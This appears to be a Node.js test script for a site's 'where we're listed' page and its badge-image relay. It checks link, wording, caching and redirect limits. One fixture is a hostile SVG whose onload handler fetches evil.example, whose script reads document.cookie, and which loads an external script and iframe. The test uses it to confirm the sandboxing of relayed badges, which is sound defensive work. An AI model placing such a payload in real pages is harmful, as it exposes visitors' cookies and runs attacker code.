#!/usr/bin/env node
// /listed prints only the listings its data file holds, and claims nothing for them.
//
//   node scripts/test-listed-page.js          (offline, no server)
//
// The rows are src/listed-places.json, each added after a GET of its address
// answered with our entry. This holds the page to that file: every row is a
// link to its entry, a badge is a picture on the page only while this server
// holds a good copy of it, every picture is loaded from our own address, the
// one no-endorsement line is printed, and no sentence of ours grades or ranks
// a service. The relay that keeps the copies (src/listed-badges.js) is held to
// its limits here too: the file's addresses only, time, size and type, one
// refresh at a time, the last good copy, and a hostile picture kept harmless. It also checks the page is
// reachable (route, footer, sitemap, page-dates source list, llms.txt) and
// that the AWS Marketplace row follows the switch that names that listing.
import "./lib/offline-stores.js"; // per-process and file backends whatever the caller exports (see the file)
import { readFileSync } from "node:fs";
import { pageText } from "./lib/html-text.js";
import { rawGet } from "./lib/raw-get.js";
import { serverSource } from "./lib/server-source.js";

let pass = 0, fail = 0;
const ok = (c, m) => { if (c) { pass++; console.log(`ok - ${m}`); } else { fail++; console.error(`FAIL - ${m}`); } };
const src = (p) => readFileSync(new URL(`../${p}`, import.meta.url), "utf8");
const BASE = "https://agent402.tools";
delete process.env.AWS_MARKETPLACE_LISTING_URL;

const { badgeId, createBadgeRelay, readSvgBadge, BADGE_MAX_BYTES, BADGE_TIMEOUT_MS } = await import("../src/listed-badges.js");
const { listedPage, listedPlaces, listedRows, LISTED_PATH, LISTED_GROUPS, LISTED_NOTE } = await import("../src/listed-page.js");
const { ledgerFooterCompact } = await import("../src/ledger-chrome.js");
const { sitemapPages, llmsTxt, llmsFullTxt } = await import("../src/seo.js");
const { PAGE_SOURCES } = await import("../src/page-dates.js");

const data = JSON.parse(src("src/listed-places.json"));
const { rows, read } = listedPlaces();
const badged = rows.filter((r) => r.badge);
// Every badge held, as the page reads them (one of them long).
const HELD = { shown: (r) => (r.badge ? { src: `/listed/badge/${badgeId(r.name)}.svg`, width: r === badged[0] ? 640 : 110, height: 20 } : null) };
const html = listedPage(BASE, { env: {}, badges: HELD });
const text = pageText(html);
const main = html.slice(html.indexOf("<main"), html.indexOf("</main>"));
const own = main.slice(0, main.indexOf("<footer") >= 0 ? main.indexOf("<footer") : main.length);

// The data file.
ok(rows.length === data.places.length && rows.length >= 10, `every entry of the data file is well formed (${rows.length} of ${data.places.length})`);
ok(/^\d{4}-\d{2}-\d{2}$/.test(data.read) && read === data.read && !Number.isNaN(Date.parse(data.read)) && Date.parse(data.read) <= Date.now() + 86400000, `the file states the day its entries were read (${data.read})`);
const kinds = new Set(LISTED_GROUPS.map((g) => g.kind));
ok(rows.every((r) => kinds.has(r.kind)), "every entry is of a kind the page has a group for");
ok(new Set(rows.map((r) => r.url)).size === rows.length && new Set(rows.map((r) => r.name)).size === rows.length, "no entry is listed twice");
ok(rows.every((r) => r.url.startsWith("https://") && (!r.badge || r.badge.startsWith("https://"))), "every address is https");
ok(rows.every((r) => /agent402/i.test(decodeURIComponent(r.url)) || /\/server\/[0-9a-f-]{32,}$/.test(r.url) || (r.kind === "feed-catalog" && /\/s\/\d+$/.test(r.url)) || (r.kind === "monthly-list" && /\/s\/most-used-\d{4}-\d{2}$/.test(r.url))), "every address is our own entry (it carries our name, the id an explorer gave our server, the number a feed catalog gave our feed, or the edition of a monthly list that placed us)");
{
  // A monthly list: one entry an edition, with the placement and the month beside
  // the name, in words that stay true after the month ends, and nothing else of the list.
  const { listEdition } = await import("../src/listed-page.js");
  const lists = rows.filter((r) => r.kind === "monthly-list");
  ok(lists.length === 1 && listEdition(lists[0]) === "November 2026" && listEdition({ kind: "monthly-list", url: "https://lists.example/s/most-used-2027-01" }) === "January 2027" && listEdition({ kind: "monthly-list", url: "https://lists.example/s/most-used" }) === "" && listEdition({ kind: "feed-catalog", url: "https://lists.example/s/x-2026-11" }) === "", `a monthly list's edition is read from its address, for that kind only (${lists.map(listEdition).join(", ")})`);
  const { listEditionsLine } = await import("../src/listed-page.js");
  const section = /Monthly lists<\/h2>([\s\S]*?)<\/section>/.exec(own)?.[1].replace(/<[^>]+>/g, " ").replace(/&#160;|↗/g, " ").replace(/\s+/g, " ").trim() || "";
  ok(section === `A monthly list by Agent Economy Report. It ranks the x402 services that it rates BBB or above by its own count of use by AI agents. The service was placed first in the November 2026 edition. ${lists[0]?.name}`, `the group says the placement and the edition's month, then the entry's name, and nothing else (${section})`);
  // What the list ranks is the group's own sentence, held word for word above; the rest is ours.
  const ours = section.replace("A monthly list by Agent Economy Report. It ranks the x402 services that it rates BBB or above by its own count of use by AI agents.", "");
  ok(!/\$\s?\d|\b(AAA?|BBB?)\b|\brat(ed|ing)\b|\bwallets?\b|\bsettled\b|\d+ (agents|calls|payments)/i.test(ours) && !/\b(this|last|current) month\b|\bis (ranked|placed) first\b|\bcurrently\b/i.test(section), "past what the list ranks, it repeats no count, rating or amount from the list, and it says nothing that stops being true when the month ends");
  const two = [{ kind: "monthly-list", url: "https://lists.example/s/most-used-2026-11" }, { kind: "monthly-list", url: "https://lists.example/s/most-used-2027-01" }];
  ok(listEditionsLine(two).includes("placed first in the November 2026 and January 2027 editions.") && listEditionsLine([{ kind: "feed-catalog", url: "https://lists.example/s/1" }]) === "" && listEditionsLine([]) === "", "two editions are named together, and a group with no edition gets no sentence");
  ok((own.match(/data-list-edition/g) || []).length === 1, "no other group carries a placement");
}
{
  // A claimed listing: one sentence for the group, the name and the link. Its
  // badge prints the directory's own endpoint count, so it is not shown; our words repeat no figure of theirs.
  const claimed = rows.filter((r) => r.kind === "claimed-directory");
  const section = /Claimed listings<\/h2>([\s\S]*?)<\/section>/.exec(own)?.[1].replace(/<[^>]+>/g, " ").replace(/&#160;|↗/g, " ").replace(/\s+/g, " ").trim() || "";
  ok(claimed.length === 1 && claimed.every((r) => r.badge === undefined && /\/providers\/agent402\.tools$/.test(r.url)) && section === `Independent directories of x402 APIs where the service is listed and the listing is claimed by us. ${claimed.map((r) => r.name).join(" ")}`, `the claimed listing group is one sentence and the entry's name, with no badge (${section})`);
  ok(section.length > 0 && !/\d/.test(claimed.reduce((t, r) => t.replace(r.name, ""), section).replace("x402 APIs", "")) && !/\bendpoints?\b|\buptime\b|\brank|\bscore|%/i.test(section), "it repeats no endpoint count, uptime figure or rank from the directory");
}
ok(rows.some((r) => r.kind === "feed-catalog") && own.includes(">Feed catalogs</h2>") && rows.filter((r) => r.kind !== "feed-catalog").every((r) => !/\/s\/\d+$/.test(r.url) || /agent402/i.test(decodeURIComponent(r.url))), "the feed catalog has its own group, and a numbered address passes for that kind only");
ok(rows.every((r) => !/agent402\.tools$/.test(new URL(r.url).hostname)), "no entry is a page of our own site");
const lines = src("src/listed-places.json").split("\n");
const entryLines = lines.filter((l) => l.includes('"url"'));
ok(entryLines.length === rows.length && entryLines.every((l) => /^ {4}\{ "name": "[^"]+", "url": "https:\/\/[^\s"]+", "kind": "[a-z-]+"(?:, "badge": "https:\/\/[^\s"]+")? \},?$/.test(l)), "each entry is one line of the shape the names test allows");

// The page prints the file, no more.
for (const r of rows) {
  const at = own.indexOf(`href="${r.url.replace(/&/g, "&amp;")}"`);
  if (at < 0) { ok(false, `the page links ${r.name}`); continue; }
  const li = own.slice(own.lastIndexOf("<li", at), own.indexOf("</li>", at));
  const img = /<img\b[^>]*>/.exec(li)?.[0] || "";
  const badge = r.badge
    ? img.includes(`src="/listed/badge/${badgeId(r.name)}.svg"`) && / width="\d+" height="\d+"/.test(img) && img.includes(`alt="Agent402 badge on ${r.name}"`) && li.indexOf("<img") < li.indexOf("</a>")
    : !img;
  ok(li.includes(`>${r.name}<`) && badge && (li.match(/<a\b/g) || []).length === 1, `the page links ${r.name} to its entry${r.badge ? ", its badge a picture inside that link with its size and alt text" : ", with no picture"}`);
}
const outside = [...own.matchAll(/<a [^>]*href="(https:\/\/[^"]+)"/g)].map((m) => m[1].replace(/&amp;/g, "&")).filter((u) => !u.startsWith(BASE));
const known = new Set(rows.map((r) => r.url));
ok(outside.length === known.size && outside.every((u) => known.has(u)), `every outside link in the page body is an address from the data file (${outside.length} links)`);
const pictures = [...own.matchAll(/<img\b[^>]*\bsrc="([^"]*)"/g)].map((m) => m[1]);
ok(pictures.length === badged.length && pictures.every((u) => /^\/listed\/badge\/[a-z0-9-]+\.svg$/.test(u)) && !/<iframe\b|<script\b[^>]*src="https:\/\/(?!agent402)/i.test(own), `every picture is loaded from our own address, and no outside image, frame or script is (${pictures.length} badges)`);
ok(badged.every((r) => !html.includes(r.badge.replace(/&/g, "&amp;")) && !html.includes(r.badge)), "the page names no badge host's address: a visitor's browser never asks one for a picture");
{
  // No copy held (just started, or a badge that is missing): the plain name link, nothing else.
  const cold = listedPage(BASE, { env: {}, badges: { shown: () => null } });
  const body = cold.slice(cold.indexOf("<main"), cold.indexOf("</main>"));
  ok(!/<img\b/.test(body.slice(0, body.indexOf("<footer") >= 0 ? body.indexOf("<footer") : body.length)) && rows.every((r) => body.includes(`href="${r.url.replace(/&/g, "&amp;")}"`)) && html.includes("A badge's picture comes from") && !cold.includes("A badge's picture"), "with no copy held, every row is its plain name link and the page says nothing about badge pictures");
  const one = listedPage(BASE, { env: {}, badges: { shown: (r) => (r === badged[1] ? null : HELD.shown(r)) } });
  ok((one.match(/src="\/listed\/badge\//g) || []).length === badged.length - 1 && one.includes(`>${badged[1].name}<`), "one badge that cannot be shown costs that row its picture alone");
  ok((await import("../src/listed-page.js")).listedPage(BASE, { env: {} }).includes(`>${badged[0].name}<`), "the page is built without waiting on a badge host");
}
ok([...own.matchAll(/<a [^>]*href="https:\/\/[^"]+"[^>]*>/g)].every((m) => /rel="noopener"/.test(m[0])), "every outside link carries rel=noopener");

// What the page says.
ok(text.includes(LISTED_NOTE) && text.split(LISTED_NOTE).length === 2 && /not an endorsement/.test(LISTED_NOTE), "the no-endorsement line is printed once");
ok(text.includes(`as read on ${data.read}`), "the page prints the day the list was read");
ok(!/\b(endorsed by|recommended by|trusted by|approved by|certified|partner(?:s|ed)?|as seen|featured|award|top[- ]rated|best|#1|verified by|rated|grade [A-F]\b|score of)\b/i.test(text.replace(LISTED_NOTE, "")), "no sentence of ours claims an endorsement, a rank or a grade");
ok(!/\b(paid|sponsor(?:ed)?)\b/i.test(own.replace(/<[^>]+>/g, " ").replace(/our paid routes/g, "")), "the page offers no paid placement");
ok(!/\u2014|\u2013/.test(text) && !/\b\d{3,}\+? tools\b/.test(text.replace(/500\+ tools/g, "")), "house style: no dashes for punctuation, no exact tool count");
ok((html.match(/<h1\b/g) || []).length === 1 && />Where we're listed\.</.test(html), "one h1, the page's name");
const groupsShown = LISTED_GROUPS.filter((g) => rows.some((r) => r.kind === g.kind));
ok(groupsShown.every((g) => own.includes(`>${g.h}</h2>`)) && !own.includes(">Marketplaces</h2>"), "each group with an entry has its heading, and a group with none is not printed");

// AWS Marketplace follows the switch that names the listing.
{
  const on = { AWS_MARKETPLACE_LISTING_URL: "https://aws.amazon.com/marketplace/pp/prodview-example" };
  ok(listedRows({}).every((r) => r.kind !== "marketplace"), "with no listing named, the page prints no marketplace row");
  const { awsPresence } = await import("../src/aws-presence.js");
  const named = awsPresence(on);
  const withAws = listedRows(on);
  ok(named ? withAws.some((r) => r.kind === "marketplace" && r.url === named.listingUrl) : withAws.every((r) => r.kind !== "marketplace"), `the AWS Marketplace row is printed exactly while the site names that listing (${named ? "named" : "not offered on this boot"})`);
  ok(listedRows({ AWS_MARKETPLACE_LISTING_URL: "https://example.com/marketplace/pp/x" }).every((r) => r.kind !== "marketplace"), "a listing address off aws.amazon.com is never printed");
}

// Reachable.
ok(LISTED_PATH === "/listed" && /app\.get\(LISTED_PATH, \(_req, res\) => htmlCache\(res, HOSTED && !listedBadges\.settled\(\) \? 30 : 300, 900\)\.send\(HOSTED \? listedPage\(BASE_URL\) : operatorNoticePage\(BASE_URL, "listed"\)\)\)/.test(serverSource()), "the hosted service serves /listed (a server run by someone else does not list the hosted company's listings as its own)");
ok(ledgerFooterCompact().includes('<a href="/listed" class="mlc-fl">listed</a>'), "the footer links /listed on every page");
ok(!/href="\/listed"/.test(src("src/ledger-home.js")), "the home page body does not link it: the footer does");
ok(sitemapPages(BASE, {}).includes(`<loc>${BASE}/listed</loc>`), "the sitemap lists /listed");
ok(llmsFullTxt(BASE, {}).includes(`(${BASE}/listed)`) && !llmsTxt(BASE, {}).includes("/security"), "llms-full.txt lists /listed beside /security and /trust (the short index carries none of the three)");
ok(Array.isArray(PAGE_SOURCES["/listed"]) && PAGE_SOURCES["/listed"].includes("src/listed-places.json"), "the page's date follows its module and its data file");
ok(html.includes(`<link rel="canonical" href="${BASE}/listed"`) && /BreadcrumbList/.test(html), "the page carries its canonical address and a breadcrumb trail");

// ---- the relay ----------------------------------------------------------------
const SVG = (text = "ok", attrs = 'width="110" height="20"') => `<svg xmlns="http://www.w3.org/2000/svg" ${attrs}><title>${text}</title></svg>`;
const answer = (body, contentType = "image/svg+xml") => ({ buffer: Buffer.from(body), contentType, status: 200 });
const thrown = (fields) => Object.assign(new Error("stub"), fields);
const DAY = 86_400_000;
const PLACES = [
  { name: "One.dir", url: "https://one.example/e", kind: "mcp-directory", badge: "https://one.example/b.svg" },
  { name: "Two", url: "https://two.example/e", kind: "mcp-directory", badge: "https://two.example/b.svg" },
  { name: "Plain", url: "https://plain.example/e", kind: "mcp-directory" },
];
const rig = (read, places = PLACES) => {
  const s = { t: Date.parse("2026-12-27T00:00:00Z"), calls: [] };
  s.relay = createBadgeRelay({ places: () => places, now: () => s.t, log: () => {}, enabled: () => true, read: async (url, opts) => { s.calls.push({ url, opts }); return read(url, s, opts); } });
  return s;
};
{
  ok(badged.length >= 7 && new Set(badged.map((r) => badgeId(r.name))).size === badged.length && badged.every((r) => /^[a-z0-9-]+$/.test(badgeId(r.name))), "each badge has its own plain id");
  const s = rig(async () => answer(SVG()));
  ok(s.relay.shown(PLACES[0]) === null && !s.relay.settled(), "before the first read there is no picture, and nothing waited for one");
  await s.relay.refresh();
  const shown = s.relay.shown(PLACES[0]);
  ok(shown?.src === "/listed/badge/one-dir.svg" && shown.width === 110 && shown.height === 20 && s.relay.shown(PLACES[2]) === null && s.relay.settled(), "after it, the picture's own size is known");
  ok(s.calls.length === 2 && s.calls.every((c) => PLACES.some((p) => p.badge === c.url)), "only the file's addresses are read");
  ok(s.calls.every((c) => c.opts.maxBytes === BADGE_MAX_BYTES && c.opts.timeoutMs === BADGE_TIMEOUT_MS && c.opts.binary === true) && BADGE_MAX_BYTES <= 64 * 1024 && BADGE_TIMEOUT_MS <= 10_000, `each read is bounded (${BADGE_MAX_BYTES} bytes, ${BADGE_TIMEOUT_MS} ms)`);
  const hop = s.calls[0].opts.beforeRedirect;
  const off = await Promise.resolve().then(() => hop("https://elsewhere.example/b.svg", "https://one.example/b.svg")).then(() => "followed", () => "refused");
  const on = await Promise.resolve().then(() => hop("https://one.example/c.svg", "https://one.example/b.svg")).then(() => "followed", () => "refused");
  ok(off === "refused" && on === "followed", "a redirect to another site is not followed, one inside the site is");
  s.t += DAY - 1000; await s.relay.refresh();
  ok(s.calls.length === 2, "a copy is kept a day");
  s.t += 2000; await s.relay.refresh();
  ok(s.calls.length === 4, "and read again after it");
}
{
  // One at a time, whoever asks.
  let open = 0, most = 0;
  const s = rig(async () => { open++; most = Math.max(most, open); await new Promise((r) => setTimeout(r, 5)); open--; return answer(SVG()); });
  await Promise.all([s.relay.refresh(), s.relay.refresh(), s.relay.refresh()]);
  s.relay.shown(PLACES[0]); s.relay.shown(PLACES[1]);
  ok(most === 1 && s.calls.length === 2, `one read is under way at a time, however many ask (${most} at once, ${s.calls.length} reads)`);
}
{
  let mode = "good";
  const s = rig(async (url) => {
    if (url !== PLACES[0].badge || mode === "good") return answer(SVG(mode));
    if (mode === "down") throw thrown({ statusCode: 504 });
    if (mode === "error page") return answer("<html>busy</html>", "text/html");
    throw thrown({ upstreamStatus: 404 });
  });
  const step = async (m) => { mode = m; s.t += DAY + 1000; await s.relay.refresh(); return s.relay.shown(PLACES[0]); };
  await s.relay.refresh();
  ok(await step("down"), "a host that does not answer: the last good copy stays");
  ok(await step("error page"), "a host that answers something else for a day: the last good copy stays");
  const before = s.calls.filter((c) => c.url === PLACES[0].badge).length;
  await s.relay.refresh();
  ok(s.calls.filter((c) => c.url === PLACES[0].badge).length === before, "a failed read is not tried again at once");
  for (let i = 0; i < 7; i++) await step("down");
  ok(s.relay.shown(PLACES[0]) === null && s.relay.shown(PLACES[1]), "a copy no longer confirmed for a week is not shown as live, and the others stay");
  ok(await step("good"), "it comes back when the badge does");
  ok((await step("withdrawn")) === null, "a badge its service has taken down is taken down here at the next read");
}
{
  // Not a picture we can place: the row keeps its plain link.
  for (const [why, body, type] of [
    ["a web page", "<html><body>not found</body></html>", "text/html"],
    ["a picture's type on a web page", "<html><svg width='10' height='10'></svg></html>", "image/svg+xml"],
    ["a picture's body under another type", SVG(), "text/html"],
    ["no size", SVG("x", ""), "image/svg+xml"],
    ["an absurd size", SVG("x", 'width="90000" height="20"'), "image/svg+xml"],
    ["declared entities", `<!DOCTYPE svg [<!ENTITY a "aaaa">]>${SVG("&a;")}`, "image/svg+xml"],
    ["an empty body", "", "image/svg+xml"],
  ]) {
    const s = rig(async () => answer(body, type));
    await s.relay.refresh();
    ok(s.relay.shown(PLACES[0]) === null && s.relay.settled(), `${why} is not shown`);
  }
  const big = rig(async () => { throw thrown({ statusCode: 413 }); });
  await big.relay.refresh();
  ok(big.relay.shown(PLACES[0]) === null, "a picture past the size limit is not shown");
  const over = rig(async () => answer(SVG("x".repeat(BADGE_MAX_BYTES))));
  await over.relay.refresh();
  ok(over.relay.shown(PLACES[0]) === null, "the size limit is held on the body itself too");
  const d = readSvgBadge(answer(`\uFEFF<?xml version="1.0"?>\n<!-- made by > us -->\n${SVG("x", "aria-label='a > b' viewBox=\"0 0 428 38\"")}`));
  ok(d.width === 428 && d.height === 38, "a size is read from the viewBox, past a prolog, a comment and a quoted angle bracket");
  const off = rig(async () => answer(SVG()));
  const still = createBadgeRelay({ places: () => PLACES, enabled: () => false, log: () => {}, read: async () => { off.calls.push(1); return answer(SVG()); } });
  await still.refresh();
  ok(off.calls.length === 0, "where the relay is not on, nothing is read");
}
{
  // Served: a hostile picture, a missing one and an id from nowhere.
  const HOSTILE = '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="120" height="20" onload="fetch(\'https://evil.example/\')"><script>document.cookie</script><script href="https://evil.example/x.js"/><image href="https://evil.example/p.png"/><foreignObject><iframe src="https://evil.example/"/></foreignObject></svg>';
  const s = rig(async (url) => { if (url === PLACES[1].badge) throw thrown({ upstreamStatus: 404 }); return answer(HOSTILE); });
  await s.relay.refresh();
  const { default: express } = await import("express");
  const { securityHeaders } = await import("../src/security-headers.js");
  const app = express();
  app.use(securityHeaders());
  app.get("/listed/badge/:id.svg", s.relay.serve);
  const srv = await new Promise((r) => { const x = app.listen(0, "127.0.0.1", () => r(x)); });
  const get = (p) => fetch(`http://127.0.0.1:${srv.address().port}${p}`);
  const reads = s.calls.length;
  const bad = await get("/listed/badge/one-dir.svg");
  const h = (n) => bad.headers.get(n) || "";
  ok(bad.status === 200 && (await bad.text()) === HOSTILE && /^image\/svg\+xml/.test(h("content-type")), "a badge is passed on as its service drew it, never edited");
  ok(h("content-security-policy") === "default-src 'none'; sandbox" && h("x-content-type-options") === "nosniff" && !bad.headers.has("set-cookie") && h("cross-origin-resource-policy") === "same-origin", `opened directly, it may run nothing and load nothing (${h("content-security-policy")})`);
  ok(/^public, max-age=\d+$/.test(h("cache-control")) && Number(h("cache-control").split("=")[1]) <= 86400, `it is kept a day at most (${h("cache-control")})`);
  const again = await rawGet(`http://127.0.0.1:${srv.address().port}/listed/badge/one-dir.svg`, { "if-none-match": h("etag") });
  ok(again.status === 304 && again.headers["content-security-policy"] === "default-src 'none'; sandbox", "a revalidation carries the same policy");
  for (const [why, path] of [["a badge that is missing", "/listed/badge/two.svg"], ["a row with no badge", "/listed/badge/plain.svg"], ["an unknown id", "/listed/badge/nope.svg"], ["an address in place of an id", "/listed/badge/https%3A%2F%2Fevil.example%2Fx.svg"], ["an object's own word", "/listed/badge/constructor.svg"]]) {
    const r = await get(path);
    const body = await r.text();
    ok(r.status === 404 && /^image\/svg\+xml/.test(r.headers.get("content-type")) && !/evil|<text|<title/.test(body) && /no-store/.test(r.headers.get("cache-control")) && r.headers.get("content-security-policy") === "default-src 'none'; sandbox", `${why}: an empty picture with 404, never a broken one or an error page, and never kept`);
  }
  ok(s.calls.length === reads, "no request for a picture made this server read an address the request named");
  await new Promise((r) => srv.close(r));
}
{
  // The file's own rows, each picture read over the wire from a local stand-in for its service.
  const { createServer } = await import("node:http");
  const http = createServer((_q, res) => { res.setHeader("content-type", "image/svg+xml"); res.end(SVG()); });
  await new Promise((r) => http.listen(0, "127.0.0.1", r));
  const origin = `http://127.0.0.1:${http.address().port}`;
  let down = "";
  const relay = createBadgeRelay({ places: () => listedPlaces().rows, enabled: () => true, log: () => {}, read: async (url) => {
    if (url === down) throw thrown({ statusCode: 504 });
    const r = await fetch(origin + new URL(url).pathname);
    return { buffer: Buffer.from(await r.arrayBuffer()), contentType: r.headers.get("content-type"), status: r.status };
  } });
  const imgs = (h) => (h.match(/<img src="\/listed\/badge\//g) || []).length;
  await relay.refresh();
  ok(imgs(listedPage(BASE, { env: {}, badges: relay })) === badged.length && badged.length >= 7, `every badge in the file is shown when its service answers (${badged.length})`);
  const one = createBadgeRelay({ places: () => listedPlaces().rows, enabled: () => true, log: () => {}, read: async (url) => { if (url === down) throw thrown({ statusCode: 504 }); return answer(SVG()); } });
  down = badged[0].badge; await one.refresh();
  const h = listedPage(BASE, { env: {}, badges: one });
  ok(imgs(h) === badged.length - 1 && h.includes(`class="ml-tap" href="${badged[0].url}">${badged[0].name}<`), "one that cannot be read is a plain named link, and the others keep their pictures");
  await new Promise((r) => http.close(r));
}
ok(/app\.get\("\/listed\/badge\/:id\.svg", \(req, res, next\) => \(HOSTED \? listedBadges\.serve\(req, res\) : next\(\)\)\)/.test(serverSource()), "only the hosted service relays the pictures");

console.log(`\n${pass} passed, ${fail} failed`);
process.exit(fail ? 1 : 0);
